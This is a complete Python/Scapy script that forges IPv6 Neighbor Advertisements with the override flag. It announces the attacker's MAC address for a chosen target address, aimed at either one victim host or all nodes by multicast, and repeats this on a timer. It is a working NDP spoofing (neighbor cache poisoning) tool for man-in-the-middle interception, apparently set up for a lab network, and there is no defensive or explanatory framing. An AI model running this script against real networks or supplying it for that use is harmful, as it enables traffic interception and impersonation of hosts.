#!/usr/bin/env python3

import argparse
import time
from datetime import datetime, timezone

from scapy.all import (
    Ether, IPv6, ICMPv6ND_NA,
    ICMPv6NDOptDstLLAddr,
    get_if_hwaddr, getmacbyip6, sendp
)

parser = argparse.ArgumentParser()
parser.add_argument("--iface", default="eth0")
parser.add_argument("--target", default="fd42:NDP_SLOT:1::20")
parser.add_argument("--victim", default="fd42:NDP_SLOT:1::10")
parser.add_argument("--broadcast", action="store_true")
parser.add_argument("--count", type=int, default=1)
parser.add_argument("--interval", type=float, default=1.0)
args = parser.parse_args()

if args.count < 1 or args.interval < 0:
    parser.error("count must be positive and interval nonnegative")

attacker_mac = get_if_hwaddr(args.iface)

if args.broadcast:
    destination_ip = "ff02::1"
    destination_mac = "33:33:00:00:00:01"
else:
    destination_ip = args.victim
    destination_mac = getmacbyip6(args.victim)

    if not destination_mac:
        parser.error("Cannot resolve victim's MAC address")

packet = (
    Ether(src=attacker_mac, dst=destination_mac)
    / IPv6(src=args.target, dst=destination_ip, hlim=255)
    / ICMPv6ND_NA(tgt=args.target, R=0, S=0, O=1)
    / ICMPv6NDOptDstLLAddr(lladdr=attacker_mac)
)

print(f"Mode: {'broadcast' if args.broadcast else 'targeted'}", flush=True)
print(f"Target IPv6 identity: {args.target}", flush=True)
print(f"Destination IPv6: {destination_ip}", flush=True)
print(f"Destination MAC: {destination_mac}", flush=True)
print(f"Advertised MAC: {attacker_mac}", flush=True)

for i in range(args.count):
    sendp(packet, iface=args.iface, verbose=False)
    timestamp = datetime.now(timezone.utc).isoformat(timespec="milliseconds")
    print(f"{timestamp} NA sent {i + 1}/{args.count}", flush=True)

    if i < args.count - 1:
        time.sleep(args.interval)
